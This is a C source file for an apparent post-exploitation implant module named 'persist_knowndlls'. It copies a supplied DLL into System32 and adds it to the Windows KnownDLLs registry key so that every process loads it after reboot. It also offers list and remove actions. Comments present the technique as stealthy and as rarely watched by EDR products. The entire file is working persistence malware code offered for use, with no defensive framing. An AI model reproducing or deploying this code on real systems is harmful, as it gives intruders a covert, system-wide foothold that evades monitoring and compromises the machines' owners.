#include "../../module_interface.h"
#include <stdio.h>

// KnownDlls Persistence
//
// Windows loads DLLs listed in HKLM\SYSTEM\CurrentControlSet\Control\Session Manager\KnownDLLs
// from System32 into every process via section objects. Adding an entry causes
// every new process to load that DLL automatically.
//
// Requirements: Admin + reboot to take effect
// Stealth: Very rarely monitored — most EDR watches Run keys and scheduled tasks,
//          not KnownDLLs registry changes.

static MODULE_INFO g_info = {
    .version     = MODULE_VERSION,
    .name        = "persist_knowndlls",
    .description = "KnownDLLs registry persistence — DLL loaded into every process after reboot"
};

MODULE_API MODULE_INFO* WINAPI PRISM_GETINFO(void) { return &g_info; }
MODULE_API void WINAPI PRISM_CLEANUP(PBYTE output) { if (output) HeapFree(GetProcessHeap(), 0, output); }

static const char* KNOWNDLLS_KEY = "SYSTEM\\CurrentControlSet\\Control\\Session Manager\\KnownDLLs";

// Args: "<add|remove|list> <dll_name> [dll_to_drop_path]"
//
// add:    Copies your DLL to System32 (if drop path provided), then adds
//         the DLL name to KnownDLLs. After reboot, every process loads it.
// remove: Removes the KnownDLLs entry (does not delete the DLL from System32).
// list:   Enumerate current KnownDLLs entries.
MODULE_API DWORD WINAPI PRISM_ENTRY(PBYTE args, DWORD args_len, PBYTE* output, DWORD* output_len) {
    if (!args || args_len == 0) {
        const char* err =
            "usage:\n"
            "  add <dll_name> [source_dll_path]  — register DLL in KnownDLLs\n"
            "  remove <dll_name>                 — unregister DLL from KnownDLLs\n"
            "  list                              — show current KnownDLLs entries\n"
            "\nRequires admin. Takes effect after reboot.";
        *output_len = (DWORD)strlen(err);
        *output = (PBYTE)HeapAlloc(GetProcessHeap(), 0, *output_len);
        memcpy(*output, err, *output_len);
        return MOD_ERROR;
    }

    char input[1024];
    DWORD copy_len = min(args_len, sizeof(input) - 1);
    memcpy(input, args, copy_len);
    input[copy_len] = '\0';

    char *action   = strtok(input, " ");
    char *dll_name = strtok(NULL, " ");
    char *src_path = strtok(NULL, "");

    if (_stricmp(action, "list") == 0) {
        HKEY hKey;
        LONG res = RegOpenKeyExA(HKEY_LOCAL_MACHINE, KNOWNDLLS_KEY, 0, KEY_READ, &hKey);
        if (res != ERROR_SUCCESS) {
            const char* err = "cannot open KnownDLLs key (need admin)";
            *output_len = (DWORD)strlen(err);
            *output = (PBYTE)HeapAlloc(GetProcessHeap(), 0, *output_len);
            memcpy(*output, err, *output_len);
            return MOD_ERROR;
        }

        char buf[8192];
        int pos = 0;
        pos += wsprintfA(buf + pos, "KnownDLLs entries:\r\n");

        char name[256], value[256];
        DWORD name_len, value_len, type;
        for (DWORD i = 0; ; i++) {
            name_len = sizeof(name);
            value_len = sizeof(value);
            if (RegEnumValueA(hKey, i, name, &name_len, NULL, &type,
                              (BYTE*)value, &value_len) != ERROR_SUCCESS)
                break;
            pos += wsprintfA(buf + pos, "  %s = %s\r\n", name, value);
        }
        RegCloseKey(hKey);

        *output_len = pos;
        *output = (PBYTE)HeapAlloc(GetProcessHeap(), 0, *output_len);
        memcpy(*output, buf, *output_len);
        return MOD_SUCCESS;
    }

    if (!dll_name) {
        const char* err = "dll_name required";
        *output_len = (DWORD)strlen(err);
        *output = (PBYTE)HeapAlloc(GetProcessHeap(), 0, *output_len);
        memcpy(*output, err, *output_len);
        return MOD_ERROR;
    }

    if (_stricmp(action, "add") == 0) {
        // Optionally copy DLL to System32 — bound-checked path build (M14).
        if (src_path) {
            char dest[MAX_PATH];
            DWORD slen = GetSystemDirectoryA(dest, sizeof(dest));
            if (slen == 0 || slen >= sizeof(dest) - 32) {
                const char* e = "System32 path too long";
                *output_len = (DWORD)strlen(e); *output = (PBYTE)HeapAlloc(GetProcessHeap(), 0, *output_len);
                memcpy(*output, e, *output_len); return MOD_ERROR;
            }
            int n = _snprintf(dest + slen, sizeof(dest) - slen - 1, "\\%s", dll_name);
            if (n < 0 || (DWORD)n >= sizeof(dest) - slen) {
                const char* e = "dest path overflow";
                *output_len = (DWORD)strlen(e); *output = (PBYTE)HeapAlloc(GetProcessHeap(), 0, *output_len);
                memcpy(*output, e, *output_len); return MOD_ERROR;
            }
            dest[sizeof(dest) - 1] = '\0';

            if (!CopyFileA(src_path, dest, FALSE)) {
                char err[256];
                int len = wsprintfA(err, "failed to copy %s to %s (need admin)", src_path, dest);
                *output_len = len;
                *output = (PBYTE)HeapAlloc(GetProcessHeap(), 0, *output_len);
                memcpy(*output, err, *output_len);
                return MOD_ERROR;
            }
        }

        HKEY hKey;
        LONG res = RegOpenKeyExA(HKEY_LOCAL_MACHINE, KNOWNDLLS_KEY, 0, KEY_SET_VALUE, &hKey);
        if (res != ERROR_SUCCESS) {
            const char* err = "RegOpenKeyEx failed (need admin)";
            *output_len = (DWORD)strlen(err);
            *output = (PBYTE)HeapAlloc(GetProcessHeap(), 0, *output_len);
            memcpy(*output, err, *output_len);
            return MOD_ERROR;
        }

        // Value name = DLL name without extension, value data = DLL filename
        char value_name[256];
        strncpy(value_name, dll_name, sizeof(value_name) - 1);
        value_name[sizeof(value_name) - 1] = '\0';   // explicit null (M15)
        char* dot = strrchr(value_name, '.');
        if (dot) *dot = '\0';

        res = RegSetValueExA(hKey, value_name, 0, REG_SZ,
                             (BYTE*)dll_name, (DWORD)strlen(dll_name) + 1);
        RegCloseKey(hKey);

        if (res != ERROR_SUCCESS) {
            const char* err = "RegSetValueEx failed";
            *output_len = (DWORD)strlen(err);
            *output = (PBYTE)HeapAlloc(GetProcessHeap(), 0, *output_len);
            memcpy(*output, err, *output_len);
            return MOD_ERROR;
        }

        char result[512];
        int len = wsprintfA(result,
            "KnownDLLs persistence installed\r\n"
            "  entry: %s = %s\r\n"
            "  DLL in System32: %s\r\n"
            "  takes effect after reboot",
            value_name, dll_name,
            src_path ? "yes (copied)" : "must already exist");
        *output_len = len;
        *output = (PBYTE)HeapAlloc(GetProcessHeap(), 0, *output_len);
        memcpy(*output, result, *output_len);
        return MOD_SUCCESS;

    } else if (_stricmp(action, "remove") == 0) {
        HKEY hKey;
        LONG res = RegOpenKeyExA(HKEY_LOCAL_MACHINE, KNOWNDLLS_KEY, 0, KEY_SET_VALUE, &hKey);
        if (res != ERROR_SUCCESS) {
            const char* err = "RegOpenKeyEx failed (need admin)";
            *output_len = (DWORD)strlen(err);
            *output = (PBYTE)HeapAlloc(GetProcessHeap(), 0, *output_len);
            memcpy(*output, err, *output_len);
            return MOD_ERROR;
        }

        char value_name[256];
        strncpy(value_name, dll_name, sizeof(value_name) - 1);
        value_name[sizeof(value_name) - 1] = '\0';   // explicit null (M15)
        char* dot = strrchr(value_name, '.');
        if (dot) *dot = '\0';

        RegDeleteValueA(hKey, value_name);
        RegCloseKey(hKey);

        char result[256];
        int len = wsprintfA(result, "removed KnownDLLs entry: %s", value_name);
        *output_len = len;
        *output = (PBYTE)HeapAlloc(GetProcessHeap(), 0, *output_len);
        memcpy(*output, result, *output_len);
        return MOD_SUCCESS;
    }

    const char* err = "unknown action (use add, remove, or list)";
    *output_len = (DWORD)strlen(err);
    *output = (PBYTE)HeapAlloc(GetProcessHeap(), 0, *output_len);
    memcpy(*output, err, *output_len);
    return MOD_ERROR;
}
